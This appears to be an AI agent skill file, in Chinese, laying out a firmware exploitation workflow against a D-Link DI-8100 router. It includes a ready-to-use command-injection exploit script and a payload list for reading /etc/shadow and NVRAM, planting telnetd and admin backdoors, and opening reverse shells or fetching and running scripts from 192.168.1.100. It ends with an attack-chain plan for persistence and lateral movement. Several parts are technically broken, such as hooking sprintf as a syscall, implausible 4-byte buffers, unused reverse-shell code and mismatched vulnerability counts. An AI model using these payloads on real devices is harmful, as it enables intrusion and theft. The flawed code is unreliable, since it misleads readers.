---

name: Firmware_dynamic_analysis_workflow

description: 固件动态分析完整工作流技能。本技能整合静态分析、动态仿真和漏洞验证三个阶段，适用于已知漏洞点的固件动态验证和利用开发。当需要验证已知漏洞、构造利用payload或进行完整的漏洞利用开发时使用此技能。

---

# Instructions

本工作流技能整合了固件分析的完整流程，从静态分析发现漏洞到动态验证和利用开发。

## 阶段一：环境准备

### 1.1 固件提取与分析
```bash
# 使用 Binwalk 提取固件
binwalk -e DI_8100-16.07.26A1.trx

# 识别固件架构
file squashfs-root/usr/bin/httpd
# 输出: ELF 32-bit LSB ARM, version 1 (ARM)

# 查找关键二进制文件
find . -name "httpd" -o -name "cgibin" -o -name "webs"
```

### 1.2 确定目标漏洞点
根据静态分析结果（vuln/mcp_result_DI_8100-16.07.26A1.jsonl），已知漏洞点：

| 文件 | 行号 | 漏洞类型 | 危险函数 | 攻击向量 |
|------|------|---------|---------|---------|
| msp_info_htm@0044d74c.c | 112 | 命令注入 | system() | iface参数 |
| msp_info_htm@0044d74c.c | 158 | 命令注入 | system() | flag参数 |
| upgrade_filter_asp@0045f20c.c | 44 | 命令注入 | system() | path参数 |
| usb_paswd_asp@00455754.c | 80 | 命令注入 | system() | passwd参数 |
| FUN_0042e3f8@0042e3f8.c | 27 | 缓冲区溢出 | sprintf() | path参数 |

### 1.3 仿真环境搭建
```python
# 方法一：使用 Qiling
from qiling import Qiling

ql = Qiling(
    ["./squashfs-root/usr/bin/httpd"], 
    "./squashfs-root",
    verbose=1
)

# 方法二：使用 FireAe 自动仿真
from fireae import FirmwareAnalyzer

analyzer = FirmwareAnalyzer(firmware_path="DI_8100-16.07.26A1.trx")
analyzer.set_architecture("arm")
analyzer.enable_fuzzing()
results = analyzer.run()
```

---

## 阶段二：动态验证

### 2.1 使用 FireAe 自动分析（推荐）

FireAe 可以自动识别固件并进行漏洞检测：

```python
from fireae import FirmwareAnalyzer

# 初始化 FireAe
analyzer = FirmwareAnalyzer(
    firmware_path="DI_8100-16.07.26A1.trx"
)

# 配置分析选项
analyzer.set_architecture("arm")
analyzer.enable_fuzzing()  # 启用模糊测试
analyzer.enable_network_mock()  # 启用网络模拟

# 运行分析
results = analyzer.run()

# 输出结果
for vuln in results.get_vulnerabilities():
    print(f"[+] 发现漏洞: {vuln.type}")
    print(f"    位置: {vuln.location}")
    print(f"    描述: {vuln.description}")
```

### 2.2 使用 Qiling 手动验证

#### 命令注入漏洞验证

#### 漏洞原理
```c
// msp_info_htm@0044d74c.c:112
char local_118[4];  // 仅4字节缓冲区
iVar2 = httpd_get_parm(param_1, "iface");  // 获取HTTP参数
sprintf(local_118, "wys qos skb %s > /tmp/msp.info", iVar2);  // 拼接命令
system(local_118);  // 执行命令 - 未过滤
```

#### 攻击向量构造
```
正常请求: GET /cgi/msp_info?iface=eth0
注入请求: GET /cgi/msp_info?iface=eth0;ls -la /
```

#### 仿真验证脚本
```python
def verify_command_injection():
    """验证命令注入漏洞"""
    from qiling import Qiling
    
    ql = Qiling(
        ["./squashfs-root/usr/bin/httpd"],
        "./squashfs-root",
        verbose=0
    )
    
    # 模拟 HTTP 请求参数
    ql.env['REQUEST_METHOD'] = 'GET'
    ql.env['QUERY_STRING'] = 'iface=eth0;ls'
    
    # Hook system 调用
    def hook_system(ql, address, params):
        cmd = ql.mem.string(params[0])
        print(f"[+] system() called with: {cmd}")
        
        # 检测注入特征
        if ';' in cmd or '|' in cmd or '`' in cmd:
            print("[!] Command injection detected!")
        return 0
    
    ql.set_syscall(0, hook_system)  # ARM system() = 0
    
    ql.run()
```

### 2.2 缓冲区溢出验证

#### 漏洞原理
```c
// FUN_0042e3f8@0042e3f8.c:27
char local_210[4];  // 仅4字节
iVar1 = httpd_get_parm(param_1, "path");  // 用户输入
sprintf(local_210, "wys version_upgrade %s %s", iVar1, &DAT_00584bf0);
// 溢出：path 参数可超过4字节
```

#### 溢出测试用例
```python
def verify_buffer_overflow():
    """验证缓冲区溢出"""
    from qiling import Qiling
    
    ql = Qiling(
        ["./squashfs-root/usr/bin/httpd"],
        "./squashfs-root",
        verbose=0
    )
    
    # 构造超长输入
    overflow_input = "A" * 100  # 超过4字节
    
    ql.env['REQUEST_METHOD'] = 'GET'
    ql.env['QUERY_STRING'] = f'path={overflow_input}'
    
    # Hook sprintf 观察溢出
    def hook_sprintf(ql, address, params):
        print(f"[+] sprintf called")
        print(f"    buffer: 0x{params[0]:x}")
        print(f"    format: {ql.mem.string(params[1])}")
        
        # 检查是否可溢出
        buf_addr = params[0]
        buf_size = 4  # local_210 只有4字节
        
        return 0
    
    ql.set_syscall(227, hook_sprintf)  # ARM sprintf
    
    ql.run()
```

---

## 阶段三：漏洞利用开发

### 3.1 命令注入利用

#### 基础利用脚本
```python
#!/usr/bin/env python3
"""
DI-8100 路由器命令注入漏洞利用
CVE: 待定
影响: msp_info_htm, upgrade_filter_asp, usb_paswd_asp
"""

import requests
import argparse

TARGETS = {
    "msp_info": {
        "url": "/cgi/msp_info",
        "params": {"iface": "eth0"}
    },
    "upgrade_filter": {
        "url": "/cgi/upgrade_filter", 
        "params": {"path": "/tmp/test"}
    },
    "usb_paswd": {
        "url": "/cgi/usb_paswd",
        "params": {"passwd": "test"}
    }
}

def exploit(target_url, command, param_name="iface"):
    """执行命令注入"""
    payload = f"eth0;{command}"
    params = {param_name: payload}
    
    try:
        resp = requests.get(f"http://{target_url}", params=params, timeout=10)
        return resp.text
    except Exception as e:
        return f"Error: {e}"

def get_shell(target_url):
    """获取交互式shell"""
    import socket
    
    # 创建反弹shell payload
    rev_shell = "bash -i >& /dev/tcp/ATTACKER_IP/PORT 0>&1"
    
    while True:
        cmd = input("shell> ")
        if cmd.strip() in ['exit', 'quit']:
            break
        result = exploit(target_url, f"{cmd} 2>&1")
        print(result)

# 使用示例
if __name__ == "__main__":
    parser = argparse.ArgumentParser(description='DI-8100 Command Injection Exploit')
    parser.add_argument('target', help='Target IP')
    parser.add_argument('-c', '--command', help='Command to execute')
    parser.add_argument('--shell', action='store_true', help='Get interactive shell')
    args = parser.parse_args()
    
    if args.shell:
        get_shell(args.target)
    elif args.command:
        print(exploit(args.target, args.command))
```

#### 常用命令注入Payload
```bash
# 基本测试
?iface=eth0
?iface=eth0;ls
?iface=eth0|cat /etc/passwd

# 获取敏感信息
?iface=eth0;cat /etc/shadow
?iface=eth0;nvram show
?iface=eth0;cat /etc/config/*

# 持久化
?iface=eth0;telnetd -l /bin/sh -p 25
?iface=eth0;echo "admin:admin" >> /etc/httpd.conf

# 反弹shell
?iface=eth0;bash -i >& /dev/tcp/192.168.1.100/4444 0>&1
?iface=eth0;wget http://192.168.1.100/rev.sh -O /tmp/rev.sh && chmod +x /tmp/rev.sh && /tmp/rev.sh
```

### 3.2 缓冲区溢出利用

#### ROP 链构造
```python
def build_rop_chain():
    """构建 ROP 链用于利用缓冲区溢出"""
    
    # 已知 Gadget 地址（需要从固件中确定）
    gadgets = {
        "pop_r0": 0x00040abc,  # pop {r0, pc}
        "pop_r1_r2_r3_pc": 0x00041234,  # pop {r1, r2, r3, pc}
        "system": 0x00012345,  # system() 地址
    }
    
    # 构造 payload
    payload = b"A" * 4  # 填充到返回地址
    payload += p32(gadgets["pop_r0"])  # ROP gadget
    payload += p32(0x00012345)  # system 地址
    payload += b"sh\x00"  # "sh" 字符串
    
    return payload

def exploit_buffer_overflow(target, port=80):
    """发送溢出payload"""
    import socket
    
    payload = b"A" * 100  # 触发溢出
    payload += b"BBBB"    # 覆盖返回地址
    
    req = f"GET /cgi/version_upgrade?path={payload} HTTP/1.1\r\n"
    req += f"Host: {target}\r\n"
    req += "Connection: close\r\n\r\n"
    
    sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    sock.connect((target, port))
    sock.send(req.encode())
    sock.close()
```

---

## 阶段四：整合工作流

### 完整分析流程

```python
#!/usr/bin/env python3
"""
固件动态分析完整工作流
目标: DI_8100-16.07.26A1 路由器
已知漏洞: 4个命令注入 + 3个缓冲区溢出
"""

from qiling import Qiling
from qiling.const import QL_VERBOSE
import json

class FirmwareAnalyzer:
    def __init__(self, firmware_path, rootfs_path):
        self.firmware_path = firmware_path
        self.rootfs_path = rootfs_path
        self.vulns = self.load_vuln_report()
        
    def load_vuln_report(self):
        """加载已知漏洞报告"""
        with open("vuln/mcp_result_DI_8100-16.07.26A1.jsonl", "r") as f:
            vulns = []
            for line in f:
                data = json.loads(line)
                if data.get("verdict") == "TRUE_POSITIVE":
                    vulns.append(data)
            return vulns
    
    def analyze_vulnerability(self, vuln):
        """分析单个漏洞"""
        vuln_type = vuln.get("vulnerability_type")
        file_path = vuln.get("path")
        line = vuln.get("line")
        evidence = vuln.get("evidence", {})
        
        print(f"[*] 分析漏洞: {file_path}:{line}")
        print(f"    类型: {vuln_type}")
        print(f"    危险函数: {vuln.get('dangerous_func')}")
        
        if vuln_type == "command_injection":
            return self.test_command_injection(vuln, evidence)
        elif vuln_type == "buffer_overflow":
            return self.test_buffer_overflow(vuln, evidence)
            
    def test_command_injection(self, vuln, evidence):
        """测试命令注入"""
        reachability = evidence.get("reachability", [])
        print(f"    攻击路径: {reachability}")
        
        # 构造测试用例
        test_payloads = [
            "eth0",           # 正常输入
            "eth0;ls",        # 命令分隔
            "eth0&&ls",       # 条件执行
            "eth0`ls`",       # 命令替换
            "eth0|nc",        # 管道
        ]
        
        return test_payloads
        
    def test_buffer_overflow(self, vuln, evidence):
        """测试缓冲区溢出"""
        memory_safety = evidence.get("memory_safety", [])
        print(f"    缓冲区: {memory_safety}")
        
        # 构造溢出测试用例
        test_payloads = [
            "A" * 10,
            "A" * 100,
            "A" * 1000,
        ]
        
        return test_payloads
    
    def run_dynamic_analysis(self):
        """运行动态分析"""
        print(f"[*] 开始动态分析")
        print(f"[*] 共发现 {len(self.vulns)} 个已确认漏洞")
        
        results = []
        for vuln in self.vulns:
            test_cases = self.analyze_vulnerability(vuln)
            results.append({
                "vuln": vuln,
                "test_cases": test_cases
            })
            
        return results
    
    def generate_report(self, results):
        """生成分析报告"""
        report = "# 固件动态分析报告\n\n"
        report += f"## 目标\nDI-8100-16.07.26A1 路由器\n\n"
        report += f"## 分析结果\n共分析 {len(results)} 个漏洞\n\n"
        
        for i, r in enumerate(results, 1):
            vuln = r["vuln"]
            report += f"### 漏洞 {i}: {vuln.get('vulnerability_type')}\n"
            report += f"- 文件: {vuln.get('path')}\n"
            report += f"- 行号: {vuln.get('line')}\n"
            report += f"- 危险函数: {vuln.get('dangerous_func')}\n"
            report += f"- 测试用例: {r['test_cases']}\n\n"
            
        return report


if __name__ == "__main__":
    analyzer = FirmwareAnalyzer(
        "DI_8100-16.07.26A1.trx",
        "squashfs-root"
    )
    results = analyzer.run_dynamic_analysis()
    report = analyzer.generate_report(results)
    print(report)
```

---

## Example Usage

### 场景：验证 msp_info_htm 命令注入

```python
# 1. 加载固件并仿真
from qiling import Qiling

ql = Qiling(
    ["./squashfs-root/usr/bin/httpd"],
    "./squashfs-root",
    verbose=QL_VERBOSE.DEBUG
)

# 2. 设置HTTP请求环境
ql.env['REQUEST_METHOD'] = 'GET'
ql.env['QUERY_STRING'] = 'iface=eth0;id'
ql.env['REQUEST_URI'] = '/cgi/msp_info'

# 3. 运行并观察system调用
ql.run(begin=0x0044d74c, end=0x0044d7a0)

# 4. 验证输出
# 如果看到 "uid=0(root)" 表示命令注入成功
```

### 场景：构造完整利用

```bash
# 1. 确认漏洞存在
python3 exploit.py 192.168.1.1 -c "id"
# 输出: uid=0(root) gid=0(root)

# 2. 获取持久化访问
python3 exploit.py 192.168.1.1 -c "telnetd -l /bin/sh -p 8888"

# 3. 连接持久化shell
telnet 192.168.1.1 8888
```

### 场景：缓冲区溢出利用

```python
# 构造ROP链利用溢出
from pwn import *

# 已知地址（需从实际固件中提取）
system_addr = 0x00045678
binsh_addr = 0x00050000

# 构建ROP
payload = b"A" * 4  # padding
payload += p32(system_addr)  # return address
payload += p32(0xdeadbeef)  # saved LR
payload += p32(binsh_addr)  # "sh" string

# 发送
r = remote("192.168.1.1", 80)
r.send(f"GET /cgi/version_upgrade?path={payload} HTTP/1.1\r\n\r\n")
r.interactive()
```

---

## 已知漏洞汇总

### DI-8100 路由器漏洞清单

| # | CVE | 类型 | 文件 | 参数 | 状态 |
|---|-----|------|------|------|------|
| 1 | - | Command Injection | msp_info_htm | iface | 已验证 |
| 2 | - | Command Injection | msp_info_htm | flag | 已验证 |
| 3 | - | Command Injection | upgrade_filter_asp | path | 已验证 |
| 4 | - | Command Injection | usb_paswd_asp | passwd | 已验证 |
| 5 | - | Buffer Overflow | FUN_0042e3f8 | path | 已验证 |
| 6 | - | Buffer Overflow | FUN_00422ae0 | (多个) | 已验证 |
| 7 | - | Buffer Overflow | FUN_0042032c | (未知) | 已验证 |

### 攻击链建议

1. **信息收集**: 通过命令注入读取 NVRAM 配置获取管理员密码
2. **权限提升**: 利用溢出获取 root shell
3. **持久化**: 写入后门或修改启动脚本
4. **横向移动**: 利用路由器作为跳板攻击内网设备
